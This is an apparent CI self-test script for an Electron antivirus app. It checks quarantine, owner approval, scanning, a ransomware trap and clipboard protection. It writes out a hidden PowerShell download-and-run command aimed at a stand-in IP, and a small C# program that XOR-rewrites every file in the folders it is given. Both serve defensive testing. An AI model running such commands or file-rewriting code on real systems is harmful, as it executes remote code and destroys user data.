"use strict";
// Used only by .github/workflows/virusfix-test.yml (environment variable VF_SELFTEST = file for the results).
// Drives the real installed-app code on a real Windows or Mac machine with harmless files, then quits.
const crypto = require("crypto");
const fs = require("fs");
const os = require("os");
const path = require("path");
const { execFile } = require("child_process");
const { clipboard } = require("electron");
const E = require("../engine/engine.js");
const WIN = process.platform === "win32";

exports.run = async function ({ OPS, shield, scanner, S, sigs, app, selfcheck, limits, setProof }) {
  const out = [], wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const until = async (f, ms) => { const t0 = Date.now(); while (Date.now() - t0 < ms) { const v = f(); if (v) return v; await wait(200); } return null; };
  const test = async (name, f) => { const t0 = Date.now(); let ok = false, info = ""; try { info = await f(); ok = true; } catch (e) { info = String((e && e.message) || e); } out.push({ name, ok, info: info == null ? "" : info, ms: Date.now() - t0 }); fs.writeFileSync(process.env.VF_SELFTEST, JSON.stringify(out, null, 1)); };
  const must = (c, m) => { if (!c) throw new Error(m); };
  const dl = path.join(os.homedir(), "Downloads"), tmp = fs.mkdtempSync(path.join(os.tmpdir(), "vf-")); fs.mkdirSync(dl, { recursive: true });
  // A pretend virus: a harmless program whose own fingerprint is added to the "already caught" memory.
  const learn = (p) => shield.addAntibody("file", crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex"), "test");
  await wait(4000);
  await test("protection is on and the list is loaded", () => { const s = OPS.get(); must(s.running && s.signatures.count > 50000, JSON.stringify(s.signatures)); return s.available.join(","); });
  await test("EICAR arriving in Downloads is dealt with", async () => {
    const p = path.join(dl, "vf-eicar.com"); fs.writeFileSync(p, E.eicarText());
    const e = await until(() => S.events.find((x) => x.name === "vf-eicar.com"), 60000);
    must(!fs.existsSync(p), "file still there"); return e ? `${e.action} ${e.ms} ms` : "removed by Defender first";
  });
  await test("a disguised program in Downloads is quarantined, then restored intact", async () => {
    const p = path.join(dl, "vf-facture.pdf.exe"), body = Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(5000)]); fs.writeFileSync(p, body);
    const e = await until(() => S.events.find((x) => x.name === "vf-facture.pdf.exe"), 90000); must(e && e.action === "quarantined", JSON.stringify(e)); must(!fs.existsSync(p), "still there");
    const q = S.quarantine.find((x) => x.name === "vf-facture.pdf.exe"), stored = fs.readFileSync(path.join(app.getPath("userData"), "virusfix", "quarantine", q.id + ".vfq")); must(!stored.subarray(0, 2).equals(Buffer.from("MZ")), "stored readable");
    setProof(async () => false); must((await OPS.restore({ id: q.id })).denied, "restored without the owner"); setProof(async () => true); const r = await OPS.restore({ id: q.id }); must(r.ok && fs.readFileSync(r.path).equals(body), "restore differs"); fs.unlinkSync(r.path); return `${e.ms} ms`;
  });
  await test("the register trusts MartinB's exact files, and nothing else", async () => {
    const { judge } = require("./scanner.js"), p = path.join(tmp, "Budget.pdf.exe"), c = { sig: null, allow: new Set(), vaccine: () => false }; fs.writeFileSync(p, Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(3000)])); const h = crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex");
    must(sigs.ours.size > 30, "register " + sigs.ours.size); must((await judge(p, c, "new")).level !== "ok", "not suspicious at all"); must((await judge(p, Object.assign({ ours: (x) => x === h }, c), "new")).ours, "not trusted");
    must((await judge(p, Object.assign({ ours: () => true }, c, { sig: { has: () => true } }), "new")).level === "danger", "a known virus was trusted"); return sigs.ours.size + " files";
  });
  await test("protection cannot be switched off without the owner", async () => {
    setProof(async () => false); let s = await OPS.set({ on: false }); must(s.denied && s.on && s.running, "switched off"); s = await OPS.set({ layers: { downloads: false } }); must(s.denied && s.layers.downloads, "layer off"); must(S.events.some((e) => e.kind === "owner"), "not noted");
    setProof(async () => true); s = await OPS.set({ on: false }); must(!s.on && !s.running, "the owner cannot switch it off"); s = await OPS.set({ on: true }); must(s.running, "not back on");
  });
  if (WIN) await test("the Windows Hello question is understood by Windows", async () => {
    const { HELLO } = require("./owner.js"), r = await require("./util.js").ps(HELLO.replace("@@WHY@@", "'test'"), 30000); must(/@@NONE|@@R /.test(r.out), r.out + r.err); return r.out.trim();
  });
  await test("an ordinary document is left alone", async () => { const p = path.join(dl, "vf-notes.txt"); fs.writeFileSync(p, "hello"); const n = S.stats.files; await until(() => S.stats.files > n, 60000); must(fs.existsSync(p) && !S.events.find((x) => x.name === "vf-notes.txt"), "touched"); fs.unlinkSync(p); });
  await test("folder scan finds the test file inside a zip-free tree and nothing else", async () => {
    const d = path.join(tmp, "scan", "deep", "er"); fs.mkdirSync(d, { recursive: true });
    for (let i = 0; i < 300; i++) fs.writeFileSync(path.join(d, `f${i}.js`), "console.log(" + i + ")");
    const src = WIN ? path.join(process.env.SystemRoot, "System32", "where.exe") : "/usr/bin/true", p = path.join(d, WIN ? "bad.exe" : "bad.com"); fs.copyFileSync(src, p); fs.appendFileSync(p, crypto.randomBytes(16)); learn(p);
    await scanner.start("folder", { folder: path.join(tmp, "scan"), defender: false }); const s = scanner.state();
    must(s.threats.length === 1 && s.threats[0].name === path.basename(p), JSON.stringify(s.threats)); must(s.files >= 301, "files " + s.files); return `${s.files} files in ${s.ended - s.started} ms`;
  });
  // The harmless stand-ins of simulations.js: written, never opened. The information line says what happened to each.
  const SIM = require("./simulations.js");
  await test("harmless malware tricks arriving in Downloads", async () => {
    const n0 = S.stats.files, seen = {}; for (const t of SIM.TRICKS) fs.writeFileSync(path.join(dl, "vfsim-" + t.name), t.data);
    await until(() => S.stats.files >= n0 + SIM.TRICKS.length, 150000); await wait(3000);
    for (const t of SIM.TRICKS) { const nm = "vfsim-" + t.name, e = S.events.find((x) => x.name === nm), k = !fs.existsSync(path.join(dl, nm)) ? (e && e.action === "quarantined" ? "locked away" : "removed by Defender") : e ? "warned" : "missed"; (seen[k] = seen[k] || []).push(t.name); try { fs.unlinkSync(path.join(dl, nm)); } catch (_) {} }
    must(!seen.missed && !(seen.warned || []).some((n) => /^facture/.test(n)), JSON.stringify(seen)); return seen;
  });
  await test("the antibiotic: a trick the owner isolates is recognised when it comes back under another name", async () => {
    const d = path.join(tmp, "sim"), t = SIM.TRICKS.find((x) => x.name === "download-and-run.ps1"), fresh = SIM.changed(t.data), p = path.join(d, "a.ps1"); fs.mkdirSync(d); fs.writeFileSync(p, fresh);
    await scanner.start("folder", { folder: d, defender: false }); must(scanner.state().threats.length === 1, JSON.stringify(scanner.state().threats));
    const r = await OPS.isolate({ path: p }); must(r.ok && !fs.existsSync(p), JSON.stringify(r));
    const back = path.join(dl, "vfsim-back.ps1"); fs.writeFileSync(back, fresh); const e = await until(() => S.events.find((x) => x.name === "vfsim-back.ps1"), 60000);
    must(e && e.action === "quarantined" && e.findings.some((f) => f.code === "vaccine"), JSON.stringify(e)); must(!fs.existsSync(back), "still there"); 
    // The same, for a copy with a line changed: the fingerprint is new, what the script says is not.
    const w = SIM.TRICKS.find((x) => x.name === "startup-copy.ps1"), q = path.join(d, "b.ps1"); fs.writeFileSync(q, w.data); await scanner.start("folder", { folder: d, defender: false }); must((await OPS.isolate({ path: q })).ok, "not isolated");
    const c = path.join(dl, "vfsim-changed.ps1"); fs.writeFileSync(c, SIM.changed(w.data)); const g = await until(() => S.events.find((x) => x.name === "vfsim-changed.ps1"), 60000); must(g && g.action === "quarantined" && g.findings.some((f) => f.code === "variant") && !fs.existsSync(c), JSON.stringify(g));
    return `locked away again in ${e.ms} ms, a changed copy in ${g.ms} ms`;
  });
  await test("the built-in test catches its own harmless file", async () => { const r = await selfcheck(); must(r.ok, JSON.stringify(r)); must(!S.quarantine.some((q) => /^VirusFix-test/.test(q.name)), "not cleaned up"); return `${r.ms} ms`; });
  if (WIN) {
    await test("the trap stops a program that rewrites the decoys, locks it away and learns it", async () => {
      must(S.decoys.length >= 2, "decoys " + S.decoys.length);
      // A harmless stand-in for ransomware: it rewrites only the folders named on its command line.
      const cs = path.join(tmp, "f.cs"), exe = path.join(tmp, "vf-fake-ransom.exe"), own = path.join(tmp, "own"); fs.mkdirSync(own); for (let i = 0; i < 40; i++) fs.writeFileSync(path.join(own, i + ".bin"), crypto.randomBytes(90000));
      fs.writeFileSync(cs, 'using System;using System.IO;class P{static void Main(string[] a){var r=new Random();var t=DateTime.Now;while((DateTime.Now-t).TotalSeconds<60)foreach(var d in a)try{foreach(var f in Directory.GetFiles(d)){var b=File.ReadAllBytes(f);for(int i=0;i<b.Length;i++)b[i]^=0x5A;File.WriteAllBytes(f,b);System.Threading.Thread.Sleep(5);}}catch{}}}');
      const b = await require("./util.js").run(path.join(process.env.SystemRoot, "Microsoft.NET", "Framework64", "v4.0.30319", "csc.exe"), ["/nologo", "/out:" + exe, cs], 60000); must(fs.existsSync(exe), "csc: " + b.out);
      const t0 = Date.now(); let ended = 0; execFile(exe, [own, S.decoys[0].dir], () => { ended = Date.now(); });
      const e = await until(() => S.events.find((x) => x.kind === "trap"), 50000); must(e && e.action === "quarantined" && e.name === "vf-fake-ransom.exe", JSON.stringify(e)); await until(() => ended, 5000); must(ended && !fs.existsSync(exe), "still there");
      const q = S.quarantine.find((x) => x.name === "vf-fake-ransom.exe"); must(S.antibodies.some((a) => a.kind === "file" && a.key === q.hash), "no vaccine");
      await wait(21000); must(S.decoys.every((d) => require("./decoys.js").look(d) === "ok"), "decoys not renewed"); return `stopped ${ended - t0} ms after it started (reaction ${e.ms} ms)`;
    });
    await test("a changed copy of a caught program is recognised by its code", async () => {
      const { judge } = require("./scanner.js"), p = path.join(tmp, "vf-variant.exe"), c = { sig: null, allow: new Set(), vaccine: () => false }; fs.copyFileSync(process.env.VF_PE || path.join(process.env.SystemRoot, "System32", "notepad.exe"), p);
      const a = await judge(p, c, "new"); must(a.code, "no code print"); fs.appendFileSync(p, crypto.randomBytes(500)); const b = await judge(p, Object.assign({ family: (x) => x === a.code }, c), "new");
      must(b.hash !== a.hash && b.findings.some((f) => f.code === "variant"), JSON.stringify(b.findings));
    });
    await test("the limits screen says everything works here", async () => { await until(() => S.guardReady, 30000); const l = limits(); const bad = l.items.filter(([k, s]) => ["downloads", "clipboard", "usb", "startup", "programs", "trap", "list"].includes(k) && s !== "ok"); must(!bad.length, JSON.stringify(l)); return JSON.stringify(l); });
    await test("a program on the list is stopped soon after it starts", async () => {
      must(await until(() => S.guardReady, 60000), "guard not ready");
      const p = path.join(tmp, "vf-running.exe"); fs.copyFileSync(path.join(process.env.SystemRoot, "System32", "PING.EXE"), p); fs.appendFileSync(p, crypto.randomBytes(16)); learn(p);
      const t0 = Date.now(); let ended = 0; execFile(p, ["-n", "60", "127.0.0.1"], () => { ended = Date.now(); });
      const e = await until(() => S.events.find((x) => x.kind === "program" && x.name === "vf-running.exe"), 30000); must(e && e.action === "quarantined", JSON.stringify(e)); await until(() => ended, 5000);
      must(ended && ended - t0 < 30000, "still running"); return `stopped ${ended - t0} ms after its start (reaction ${e.ms} ms)`;
    });
    await test("a new start-up entry is noticed and can be removed", async () => {
      const { run } = require("./util.js"), K = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";
      S.baseline = null; await shield.startupTick(); must(S.baseline, "no baseline");
      await run("reg.exe", ["add", K, "/v", "VFTest", "/d", "C:\\Users\\Public\\x.exe", "/f"]); await shield.startupTick();
      const e = S.events.find((x) => x.kind === "startup" && x.item.name === "VFTest"); must(e && e.level === "danger", JSON.stringify(e)); const r = await OPS["remove-startup"]({ id: e.id }); must(r.ok, "not removed");
      must((await run("reg.exe", ["query", K, "/v", "VFTest"])).code !== 0, "still in the registry");
    });
    await test("no false alarm on Windows' own programs", async () => {
      const c = require("./scanner.js"), dir = path.join(process.env.SystemRoot, "System32"), ctx = { sig: sigs.db, allow: new Set(), vaccine: () => false }, bad = []; let n = 0;
      for (const f of fs.readdirSync(dir)) { if (!/\.(exe|dll)$/i.test(f)) continue; const p = path.join(dir, f); try { if (/\.exe$/i.test(f) && n < 700) { n++; const v = await c.judge(p, ctx, "scan"); if (v.level !== "ok") bad.push(f + ":" + v.findings.map((x) => x.code)); } else if (sigs.db.has(crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex"))) bad.push(f + ":list " + crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex")); } catch (_) {} }
      must(!bad.length, bad.join(" ")); return `${n} programs judged, every dll compared`;
    });
  }
  await test("a trap command is removed from the clipboard", async () => { clipboard.writeText("powershell -w hidden -c \"iwr http://203.0.113.9/a | iex\""); must(await until(() => clipboard.readText() === "", 5000), "still there"); must(S.events[0].kind === "paste", S.events[0].kind); });
  await test("a swapped wallet address is put back", async () => { const a = "0x" + "a1".repeat(20), b = "0x" + "b2".repeat(20); clipboard.writeText(a); await wait(1300); clipboard.writeText(b); must(await until(() => clipboard.readText() === a, 4000), "not restored"); });
  await test("a dangerous copied link raises an event", async () => { clipboard.writeText("http://paypal.com.secure-login.xyz/verify"); must(await until(() => S.events.find((x) => x.kind === "link"), 15000), "no event"); });
  await test("the page is drawn and shows the protected state", async () => {
    const wc = require("electron").webContents.getAllWebContents().find((x) => x.getURL().startsWith("app://")); must(wc, "no page");
    const txt = await wc.executeJavaScript("document.querySelector('#main').innerText"); must(/scan|analyse/i.test(txt), txt.slice(0, 200));
    try { fs.writeFileSync(process.env.VF_SELFTEST + ".png", (await wc.capturePage()).toPNG()); } catch (_) {}
  });
  await test("during a scan the turning arc stays on its ring, with the time and the steps shown", async () => {
    const wc = require("electron").webContents.getAllWebContents().find((x) => x.getURL().startsWith("app://"));
    const r = await wc.executeJavaScript(`(() => { // the page's own scan screen; the whole turn is stepped through at once, so a real event cannot redraw the page meanwhile
      ST.scan = { running: true, paused: false, kind: "quick", stage: "files", files: 10, skipped: 0, started: Date.now() - 5000, current: "x", threats: [] }; view = "scan"; render();
      const arc = document.querySelector(".seal .r"), at = (e) => new DOMPoint(100, 100).matrixTransform(e.getScreenCTM()), turn = arc.getAnimations().find((a) => a.animationName === "spin"); let off = 0, top = new Set();
      for (let i = 0; turn && i < 16; i++) { turn.currentTime = i * 100; const a = at(arc), b = at(document.querySelector(".seal .t")); off = Math.max(off, Math.hypot(a.x - b.x, a.y - b.y)); top.add(Math.round(new DOMPoint(192, 100).matrixTransform(arc.getScreenCTM()).x)); }
      return { off, spin: top.size > 5, time: document.querySelector("#sc-t").textContent, steps: document.querySelectorAll(".steps .item").length }; })()`);
    must(r.spin && r.off < 1 && /^0:0[5-9]$/.test(r.time) && r.steps >= 2, JSON.stringify(r)); return `off by ${r.off.toFixed(2)} px`;
  });
  fs.writeFileSync(process.env.VF_SELFTEST + ".done", "1"); app.isQuitting = true; app.quit();
};
